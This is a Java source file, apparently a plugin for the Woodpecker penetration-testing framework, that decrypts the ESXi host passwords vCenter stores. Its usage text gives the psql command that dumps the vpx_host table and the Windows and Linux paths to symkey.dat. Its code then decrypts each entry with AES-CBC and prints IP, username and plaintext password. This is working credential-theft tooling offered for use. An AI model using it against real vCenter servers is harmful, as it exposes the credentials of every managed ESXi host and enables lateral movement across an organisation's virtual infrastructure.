package me.gv7.woodpecker.plugin.helpers;

import me.gv7.woodpecker.plugin.*;

import javax.crypto.Cipher;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.SecretKeySpec;
import java.io.*;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.util.ArrayList;
import java.util.Base64;
import java.util.List;
import java.util.Map;

/**
 * vCenter密码解密Helper
 * 解密vCenter存储的ESXi主机密码
 */
public class VcenterPasswordDecrypt implements IHelper {

    @Override
    public String getHelperTabCaption() {
        return "vCenter密码解密";
    }

    @Override
    public IArgsUsageBinder getHelperCutomArgs() {
        List<IArg> args = new ArrayList<>();

        // password.enc文件路径参数
        final IArg encPath = HelperPluginInfo.pluginHelper.createArg();
        encPath.setName("password.enc路径");
        encPath.setDefaultValue("password.enc");
        encPath.setDescription("加密密码文件路径，从psql导出\n" +
            "获取命令: psql -h 127.0.0.1 -p 5432 -U vc -d VCDB -c \"select ip_address,user_name,password from vpx_host;\" > password.enc");
        encPath.setRequired(true);
        encPath.setType(IArg.ARG_TYPE_STRING);
        args.add(encPath);

        // symkey密钥字符串
        final IArg keyContent = HelperPluginInfo.pluginHelper.createArg();
        keyContent.setName("symkey密钥");
        keyContent.setDefaultValue("06ef68fa34a25fd2e311174dce6ae6ecad3618e2e6a7ee0847249960fc4148f6");
        keyContent.setDescription("symkey.dat文件内容\n" +
            "Windows路径: C:\\ProgramData\\VMware\\vCenterServer\\cfg\\vmware-vpx\\ssl\\symkey.dat\n" +
            "Linux路径: /etc/vmware-vpx/ssl/symkey.dat");
        keyContent.setRequired(true);
        keyContent.setType(IArg.ARG_TYPE_STRING);
        args.add(keyContent);

        IArgsUsageBinder binder = HelperPluginInfo.pluginHelper.createArgsUsageBinder();
        binder.setArgsList(args);
        binder.setUsage("vCenter ESXi主机密码解密工具\n\n" +
            "使用方法:\n" +
            "1. 通过psql查询获取加密密码文件(password.enc)\n" +
            "2. 从vCenter服务器获取symkey.dat文件内容\n" +
            "3. 填入路径和密钥进行解密\n\n" +
            "解密原理:\n" +
            "- 算法: AES-128-CBC\n" +
            "- 密钥: symkey.dat文件内容(hex字符串)\n" +
            "- IV: base64解码后前16字节\n" +
            "- 密文: base64解码后剩余字节");
        return binder;
    }

    @Override
    public void doHelp(Map<String, Object> customArgs, IResultOutput result) throws Throwable {
        String encPath = (String) customArgs.get("password.enc路径");
        String keyContent = (String) customArgs.get("symkey密钥");

        result.infoPrintln("[*] vCenterESXi密码解密工具");
        result.infoPrintln("[*] ========================================");

        // 获取密钥
        String key = keyContent.trim();
        result.infoPrintln("[*] 使用输入的symkey密钥");

        if (key == null || key.isEmpty()) {
            result.errorPrintln("[-] 错误: symkey密钥不能为空");
            return;
        }
        result.infoPrintln("[*] 密钥长度: " + key.length() + " 字符");

        // 从文件读取加密密码
        List<EncryptedPassword> encryptedPasswords = parseEncryptedPasswordsFromFile(encPath);
        result.infoPrintln("[*] 从文件读取加密密码: " + encPath);

        if (encryptedPasswords.isEmpty()) {
            result.errorPrintln("[-] 错误: 未找到有效的加密密码");
            return;
        }
        result.infoPrintln("[*] 找到 " + encryptedPasswords.size() + " 个加密密码");
        result.infoPrintln("[*] ========================================");

        // 解密
        result.successPrintln("\n[+] 解密结果:");
        result.successPrintln("[+] " + String.format("%-18s | %-12s | %s", "IP Address", "Username", "Password"));
        result.successPrintln("[+] " + repeatString("-", 60));

        for (EncryptedPassword ep : encryptedPasswords) {
            try {
                String decryptedPassword = decryptPassword(key, ep.encryptedPassword);
                result.successPrintln("[+] " + String.format("%-18s | %-12s | %s",
                    ep.ipAddress, ep.username, decryptedPassword));
            } catch (Exception e) {
                result.errorPrintln("[-] 解密失败 " + ep.ipAddress + ": " + e.getMessage());
            }
        }
    }

    /**
     * Java 8 兼容的字符串重复方法
     */
    private String repeatString(String str, int count) {
        StringBuilder sb = new StringBuilder(str.length() * count);
        for (int i = 0; i < count; i++) {
            sb.append(str);
        }
        return sb.toString();
    }

    /**
     * 加密密码数据结构
     */
    private static class EncryptedPassword {
        String ipAddress;
        String username;
        String encryptedPassword;

        EncryptedPassword(String ipAddress, String username, String encryptedPassword) {
            this.ipAddress = ipAddress;
            this.username = username;
            this.encryptedPassword = encryptedPassword;
        }
    }

    /**
     * 从文件解析加密密码
     */
    private List<EncryptedPassword> parseEncryptedPasswordsFromFile(String filePath) throws IOException {
        File file = new File(filePath);
        if (!file.exists()) {
            throw new FileNotFoundException("password.enc文件不存在: " + filePath);
        }
        String content = new String(Files.readAllBytes(file.toPath()), StandardCharsets.UTF_8);
        return parseEncryptedPasswordsFromText(content);
    }

    /**
     * 从文本解析加密密码
     * 核心逻辑: 找到每行中*开头的字符串，以|分割，用IP正则匹配IP地址
     */
    private List<EncryptedPassword> parseEncryptedPasswordsFromText(String text) {
        List<EncryptedPassword> result = new ArrayList<>();

        // 统一换行符处理
        text = text.replace("\r\n", "\n").replace("\r", "\n");
        String[] lines = text.split("\n");

        for (String line : lines) {
            // 找到*开头且包含base64字符的位置
            int starIndex = -1;
            for (int i = 0; i < line.length(); i++) {
                if (line.charAt(i) == '*') {
                    // 检查后面是否是base64字符
                    if (i + 1 < line.length() && isBase64Char(line.charAt(i + 1))) {
                        starIndex = i;
                        break;
                    }
                }
            }

            if (starIndex == -1) {
                continue; // 没有找到*开头的加密密码
            }

            // 提取加密密码（从*后开始到行尾或空格）
            String passwordPart = line.substring(starIndex + 1).trim();
            // base64字符串不包含空格，取到第一个空格或行尾
            int spaceIndex = passwordPart.indexOf(' ');
            if (spaceIndex > 0) {
                passwordPart = passwordPart.substring(0, spaceIndex);
            }
            passwordPart = passwordPart.trim();

            if (passwordPart.isEmpty()) {
                continue;
            }

            // 按|分割整行
            String[] parts = line.split("\\|");
            String ip = "Unknown";
            String username = "Unknown";

            // 用正则匹配IP地址
            for (String part : parts) {
                String trimmed = part.trim();
                if (isValidIP(trimmed)) {
                    ip = trimmed;
                } else if (!trimmed.contains("*") && !trimmed.isEmpty() && !isValidIP(trimmed) && !ip.equals("Unknown")) {
                    // 在找到IP之后，且不包含*的部分，可能是username
                    if (username.equals("Unknown")) {
                        username = trimmed;
                    }
                }
            }

            result.add(new EncryptedPassword(ip, username, passwordPart));
        }
        return result;
    }

    /**
     * 检查字符是否是base64有效字符
     */
    private boolean isBase64Char(char c) {
        return (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') ||
               (c >= '0' && c <= '9') || c == '+' || c == '/';
    }

    /**
     * 验证IP地址格式
     */
    private boolean isValidIP(String ip) {
        if (ip == null || ip.isEmpty()) {
            return false;
        }
        // IPv4正则
        String ipv4Pattern = "^((25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\\.){3}(25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)$";
        return ip.matches(ipv4Pattern);
    }

    /**
     * 解密单个密码
     */
    private String decryptPassword(String key, String encryptedPassword) throws Exception {
        // 密钥转换为字节数组（hex编码）
        byte[] keyBytes = hexStringToByteArray(key);

        // Base64解码加密密码
        byte[] content = Base64.getDecoder().decode(encryptedPassword);

        // 前16字节为IV
        byte[] ivBytes = new byte[16];
        System.arraycopy(content, 0, ivBytes, 0, 16);

        // 剩余部分为密文
        byte[] encryptedBytes = new byte[content.length - 16];
        System.arraycopy(content, 16, encryptedBytes, 0, encryptedBytes.length);

        // AES-CBC解密
        SecretKeySpec keySpec = new SecretKeySpec(keyBytes, "AES");
        IvParameterSpec ivSpec = new IvParameterSpec(ivBytes);

        Cipher cipher = Cipher.getInstance("AES/CBC/PKCS5Padding");
        cipher.init(Cipher.DECRYPT_MODE, keySpec, ivSpec);

        byte[] decryptedBytes = cipher.doFinal(encryptedBytes);

        // 去除PKCS7填充
        return pkcs7Unpadding(decryptedBytes);
    }

    /**
     * PKCS7 Unpadding
     */
    private String pkcs7Unpadding(byte[] data) {
        int length = data.length;
        int paddingLength = data[length - 1] & 0xFF;
        if (paddingLength > length || paddingLength > 16) {
            return new String(data, StandardCharsets.UTF_8);
        }
        byte[] result = new byte[length - paddingLength];
        System.arraycopy(data, 0, result, 0, result.length);
        return new String(result, StandardCharsets.UTF_8);
    }

    /**
     * Hex字符串转字节数组
     */
    private byte[] hexStringToByteArray(String hex) {
        // 移除可能的空白字符
        hex = hex.replaceAll("\\s+", "");

        // 如果不是有效的hex字符串，尝试直接使用原始字节
        if (hex.length() % 2 != 0) {
            // 可能是原始密钥内容，需要转换为hex
            return convertKeyToHexBytes(hex);
        }

        int len = hex.length();
        byte[] data = new byte[len / 2];
        for (int i = 0; i < len; i += 2) {
            data[i / 2] = (byte) ((Character.digit(hex.charAt(i), 16) << 4)
                + Character.digit(hex.charAt(i + 1), 16));
        }
        return data;
    }

    /**
     * 将原始密钥内容转换为hex字节数组
     * symkey.dat文件可能是原始字符，需要转换为hex编码的字节
     */
    private byte[] convertKeyToHexBytes(String key) {
        // 如果key看起来已经是hex字符串（只包含0-9a-fA-f）
        if (key.matches("[0-9a-fA-F]+") && key.length() >= 32) {
            int len = key.length();
            byte[] data = new byte[len / 2];
            for (int i = 0; i < len; i += 2) {
                data[i / 2] = (byte) ((Character.digit(key.charAt(i), 16) << 4)
                    + Character.digit(key.charAt(i + 1), 16));
            }
            return data;
        }

        // 否则将每个字符转换为对应的hex值
        // symkey.dat存储的是随机字符，每个字符的ASCII值即为密钥字节
        StringBuilder hexBuilder = new StringBuilder();
        for (char c : key.toCharArray()) {
            hexBuilder.append(String.format("%02x", (int) c));
        }

        String hexString = hexBuilder.toString();
        int len = hexString.length();
        byte[] data = new byte[len / 2];
        for (int i = 0; i < len; i += 2) {
            data[i / 2] = (byte) ((Character.digit(hexString.charAt(i), 16) << 4)
                + Character.digit(hexString.charAt(i + 1), 16));
        }
        return data;
    }
}